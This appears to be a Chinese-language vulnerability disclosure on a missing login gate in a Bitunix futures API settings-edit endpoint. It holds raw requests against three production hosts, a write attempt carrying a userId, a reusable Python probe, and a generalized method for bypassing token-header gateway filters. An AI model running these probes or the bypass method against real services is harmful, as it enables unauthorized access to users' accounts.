# Bitunix futures-toc-core 私有写 handler 缺失登录门（匿名 code0 + 服务端设置对象）

- 目标：`https://api.bitunix.com`；同一缺陷亦见白标宿主 `https://api.bitunixvip.com`、`https://api.bitunixvip.net`
- 入口：`POST /futures-toc-core/api/private/v1/user/setting/edit`（`Content-Type: application/json`）
- 归类：unauthorized / 缺失登录鉴权
- 严重度：high（未授权可达私有写 handler + 跨 3 个生产宿主的模板级缺门）；但影响边界已收窄，见第 8、9 节
- 观测时间：2026-11-09 13:43~13:45 / 13:49~13:51 (+08)

---

## 1. 前置条件

1. `api.bitunix.com:443`（及两个白标 vip 域）可达。
2. 完全匿名：**零 Cookie / 零 Token / 零账号 / 零 Authorization**。
3. 客户端必须能直连（或显式指定可用代理）：
   - curl：`--noproxy '*'`（Windows 用 `curl.exe`），证书问题加 `-k`
   - python requests：`verify=False`、`trust_env=False`
   - 若本机有 TUN / fake-IP / 全局代理，务必先做 `GET /` 基线，确认拿到的是真实业务响应而不是代理拦截页。
4. **只发送空体 `{}` 或不存在的字段名**；身份位差分也只能用自建/授权 uid，不携带任何真实第三方可写值。

---

## 2. 复现步骤与判据

### 2.1 读基线（对照组）

```http
GET /futures-toc-core/api/private/v1/user/setting HTTP/1.1
Host: api.bitunix.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Accept: application/json
```

实测回显：

```
HTTP/1.1 200 / 36B / sha16=0e60339639f68064
{"code":10021,"msg":"Not logged-in"}
```

判据：同一命名空间的**读**接口对匿名请求正常执行登录检查 ⇒ 基线成立。

### 2.2 核心一发（阳性）

```http
POST /futures-toc-core/api/private/v1/user/setting/edit HTTP/1.1
Host: api.bitunix.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/json
Origin: https://www.bitunix.com
Referer: https://www.bitunix.com/
Content-Length: 2

{}
```

实测回显：

```
HTTP/1.1 200
Content-Type: application/json;charset=utf-8
cf-cache-status: DYNAMIC
eagleeye-traceid: 205aff48f520e949b2365c9037ff72f2

{"code":0,"data":{"limitConfirm":true,"marketConfirm":true,"marketCloseAllConfirm":true,
"stopConfirm":true,"stopProfitLossConfirm":true,"scaledConfirm":true,"baseType":1,
"orderPageStyle":2,"klinePosition":1,"positionMode":1,"longShortType":1,
"trailingStopOpenConfirm":true,"trailingStopCloseConfirm":true,"orderAmountBtn":1,
"positionReverseConfirm":true,"positionStopProfitLossConfirm":true,"lossOpenConfirm":true,
"stockFuturesConfirm":false,"splitPositionConfirm":true,"percentBtn1":25,"percentBtn2":50,
"percentBtn3":75,"percentBtn4":100,"largeOrderConfirm":false,"largeOrderThreshold":100},
"msg":"Success"}
```

608B，`sha16=f2dfbf262a0becc4`。`data` 为 25 项服务端用户设置对象（limitConfirm / marketConfirm /
marketCloseAllConfirm / stopConfirm / positionMode / orderPageStyle / longShortType /
trailingStop* / orderAmountBtn / positionReverseConfirm / percentBtn* / largeOrderThreshold 等）。

判据：HTTP 200 + `code:0` + `data` 为非空服务端设置对象 + `msg:"Success"`。

### 2.3 稳定性（同出口连发 3 次，间隔 3.4s）

三次均返回 `200 / 608B / sha16=f2dfbf262a0becc4`，**逐字节一致** ⇒ 稳定可复现，非抖动。

### 2.4 Token 头存在即触发鉴权（关键反证）

```http
POST /futures-toc-core/api/private/v1/user/setting/edit HTTP/1.1
Host: api.bitunix.com
Content-Type: application/json
Token: <随机32位hex>

{}
```

实测回显：

```
HTTP/1.1 200 / 77B
{"code":"10002","msg":"Invalid or expired token","data":null,"success":false}
```

- 带随机 32 位 hex Token → `10002 Invalid or expired token`
- `Token:` 空值 → 又回到 `608B / code0`

⇒ 网关的 token 过滤器**只在 Token 头存在时才校验**，缺头即直接进入业务 handler（不是"匿名放行"，是"未挂门"）。

### 2.5 负控（排除统一兜底 / WAF 伪造 200）

```http
POST /futures-toc-core/api/private/v1/order/cancel-all HTTP/1.1
Host: api.bitunix.com
Content-Type: application/json

{}
```

实测回显：

```
HTTP/1.1 200 / 36B
{"code":10021,"msg":"Not logged-in"}
```

⇒ 同批、同出口、同匿名条件下，其它私有写路由正常回 `10021`，说明不是"全站 200 兜底"、也不是 WAF 伪造。

### 2.6 排除 CDN 缓存串号

D1 响应头：

- `cf-cache-status: DYNAMIC`
- `x-request-id` / `eagleeye-traceid`：每发唯一
- `Date`：实时

⇒ 非 CDN 缓存命中。

### 2.7 入参被忽略（服务端侧对象，非前端常量模板）

- 请求 body 换成仅不存在字段：`{"__probe1__":1,"__probe2__":"x"}` → 仍回同一 608B。
- 前端 bundle `index-D7l4OK00.js`：该路径的封装函数 `Er()` 仅在 `loginStatus=true` 时发请求，未登录只写
  `localStorage(USER_SETTING_LOCAL_KEY)`；客户端默认对象 `de` 与返回 608B **不同形**（缺
  `marketCloseAllConfirm` / `trailingStop*` / `positionMode` / `longShortType`，`orderPageStyle` 1 vs 2）。

⇒ 608B 是服务端侧设置对象，不是前端常量模板。

---

## 3. 跨宿主：模板级扩散（3 个生产宿主逐字节同形）

对白标宿主复打同一空体请求：

```http
POST /futures-toc-core/api/private/v1/user/setting/edit HTTP/1.1
Host: api.bitunixvip.com
Content-Type: application/json

{}
```

```
HTTP/1.1 200 / 608B / sha16=f2dfbf262a0becc4 / {"code":0,...,"msg":"Success"}
Server: nginx/1.30.1
X-Client-Ip: 93.114.98.241
Cache-Control: max-age=0, no-cache, no-store
```

`Host: api.bitunixvip.net` 同路径同请求：**逐字节同形**。

同宿主负控（证明白标宿主上同样只有这个 handler 缺门）：

```
POST /futures-toc-core/api/private/v1/order/cancel-all   {} → 200 / 36B / {"code":10021,"msg":"Not logged-in"}
GET  /futures-toc-core/api/private/v1/user/setting           → 200 / 36B / {"code":10021,"msg":"Not logged-in"}
```

⇒ 同一模板被部署到 3 个生产入口，非单宿主个例。

---

## 4. 影响边界：决定性否定证据（本轮新增）

### 4.1 body 身份位被忽略 ⇒ 不构成任意用户设置读取（非 IDOR）

```
{"userId":386896395}   → 200 / 608B / sha16=f2dfbf262a0becc4
{"uid":386896395}      → 同上
{"userId":999999999}   → 同上
{"uid":999999999}      → 同上
{"accountId":386896395}→ 同上
{}                     → 同上
```

6 发响应逐字节同形，data 逐字段 diff 为空，且不存在用户 id 与自建 id 响应无差异
⇒ **不按身份取数**，「任意用户设置读取」不成立，不要按 IDOR 升级。

### 4.2 匿名写入不可观测 ⇒ 未取得「写他人设置」证据（未测，非阴性）

```
写：{"userId":386896395,"orderPageStyle":1}  → 200 / 608B / 返回体 orderPageStyle 仍为 2
读：{"userId":386896395}                     → 200 / 608B / orderPageStyle 仍为 2
回滚：{"userId":386896395,"orderPageStyle":2} → 同形
```

端点不回显写入值，也无可观测持久化。本端点不能自证写入是否落库，故：
- **不主张**已篡改任何账户设置；
- 持久化维度记为**未测**（不是阴性），复核方式是用带活登录态的 `GET /user/setting`
  或 App 端设置页读回；只有读回显示新值才可升级为「匿名篡改交易偏好」。

### 4.3 前缀变体不是同一入口

```
/web/api/private/v1/user/setting/edit  → 404 / 112B Spring JSON（path 回显 /api/private/v1/user/setting/edit）
/app/api/private/v1/user/setting/edit  → 同上
```

⇒ 走了不同前缀解析，路径被剥离后未命中该 handler，**不并入**本缺陷计数。

---

## 5. 整族筛查（同批 24 发，用于定性"单点漏门"）

| 路由 | 匿名空体回显 | 解读 |
|---|---|---|
| `position/reverse` | `10021` | 登录门在位 |
| `order/cancel-all` | `10021` | 登录门在位（负控） |
| `stop/cancel` | `10021` | 登录门在位 |
| `trailing-stop/cancel-open` | `10021` | 登录门在位 |
| `market/config/leverage/update` | `code2`「must not be null」类 | DTO 校验先于鉴权，仅说明已进 handler |
| `market/config/split/leverage/update` | `code2` | 同上 |
| `stop-profit-loss/create` | `code2` | 同上 |
| `order/cancel` | `code2` | 同上 |
| `position/close/limit` \| `market` | `code2` | 同上 |
| `stop/limit/close` | `code2` | 同上 |
| `order/market` | `code2` | 同上 |
| `order/limit` | `code2` | 同上 |
| `user/asset-mode/update` | `code2` | 同上 |
| **`user/setting/edit`** | **`code0` + 608B** | **本次命中** |

全族仅 `user/setting/edit` 回 `code0` ⇒ 单个 handler 缺失登录门，而非整类策略放开。

---

## 6. 可复用探针（python3，直连、忽略系统代理）

```python
import hashlib, json, time, requests

HOSTS = ["api.bitunix.com", "api.bitunixvip.com", "api.bitunixvip.net"]
PATH  = "/futures-toc-core/api/private/v1/user/setting/edit"
S = requests.Session()
S.trust_env = False          # 忽略 TUN/全局代理
S.verify = False             # 测试环境自签/中间证书

def hit(host, body, headers=None):
    h = {"Content-Type": "application/json", "Origin": "https://www.bitunix.com"}
    if headers:
        h.update(headers)
    r = S.post(f"https://{host}{PATH}", data=json.dumps(body), headers=h, timeout=20)
    b = r.content
    return r.status_code, len(b), hashlib.sha256(b).hexdigest()[:16], b[:300]

for host in HOSTS:
    print(host, hit(host, {}))
    time.sleep(3.4)          # 逐发 ≥3s，避免触发风控
# 负控 / 读基线 / Token 反证 / 身份位差分 同法构造
```

判据汇总：3 宿主均 `200 / 608 / f2dfbf262a0becc4`，而 `GET user/setting` 与
`POST order/cancel-all` 均 `10021`，带随机 Token 头为 `10002`。

---

## 7. 失败时的常见原因

1. **全程回 10021**：出口被前置网关按源 IP 白名单/风控，或本机 TUN 拿到假响应。换直连出口
   （`--noproxy '*'`）并用响应头 `X-Client-Ip` 自证出口 IP。
2. **回 403 / HTML 拦截页**：被 CDN / WAF 拦。先跑 `GET /` 基线确认通道正常。
3. **body 不是 608B**：该产品/环境版本不同，重新采集 sha16 与字段清单再判定，不要拿本条的回显硬套。
4. **疑似缓存**：先看 `cf-cache-status` 与 `x-request-id` 是否逐发唯一。
5. **白标宿主回 10021 或响应不同形**：说明该白标未同步同版后端，按单宿主结论处理，不要宣称跨宿主。

---

## 8. 影响边界（如实主张）

- 已证实：**未授权可达私有写 handler** 并取得**服务端默认设置对象**（25 字段 UI 偏好），且跨 3 个生产宿主同形。
- 已证否：body 内 `userId/uid/accountId` 被忽略 ⇒ 非 IDOR，未读取任何他人设置。
- 未测：匿名写入是否真正落库（端点不回显、无可观测持久化），需活会话读回复核。
- **不主张**资金级、不主张账号接管、不主张已篡改他人交易偏好。
- 若后续读回证明写入落库，再按「匿名篡改他人交易偏好 / 设置读写面失控」升级。

---

## 9. 证伪条件（任一出现即本结论不成立）

1. 同一空体请求换任一 egress / UA 后回 `code10021`；
2. 响应 `data` 随 `userId` / `uid` 变化（说明按身份取数，另按 IDOR 升级，本条的"非 IDOR"结论作废）；
3. 带 `orderPageStyle` 写入后任一读回显示新值（说明匿名写持久化，可升级影响面）；
4. 第二/第三宿主回 `10021` 或响应体不同形（则降级为单宿主个例）；
5. 响应头出现 `cf-cache-status: HIT` 或 `age>0`（则为缓存串号）；
6. `GET` 匿名也回同一 608B 对象（则属公共默认模板，另立结论）。

实测 1~6 均未出现（第 3 条为"未观测到"而非"观测为否"，注意措辞）。

---

## 10. 复用要点（同类自研网关通用打法）

- 私有 API 的鉴权门常常是**自定义 Token 头 + 网关过滤器**，过滤器逻辑是「头存在 → 校验」，
  于是「不带头」比「带错头」更容易穿过去。
- 优先找**同命名空间内的读/写兄弟路由**做对照：读路由回登录错误、写路由回业务成功 ⇒ 写侧漏门。
- 必须做三件事防误判：① 同批负控（其它写路由回 10021）；② 头证据（`cf-cache-status` / 每次唯一
  request-id / 实时 Date）；③ 连发 3 次比对 sha16。
- **命中后立刻做身份位差分**：同端点改 `userId/uid/accountId` 看响应是否分叉。若不分叉，说明不按身份
  取数，立即放弃 IDOR 叙事，别把"泄露默认对象"吹成"任意用户数据读取"。
- 写语义路由只发空体或不存在的字段名，确认可达即停；要验证持久化，必须用**另一个可信读通道**
  （带活会话的 GET / App 端）复核，不能拿同一个不回显的写 handler 自证。
- 同产品多个域名（主站 + 白标）要逐个复打：同形即模板级扩散，不同形则按单宿主降级。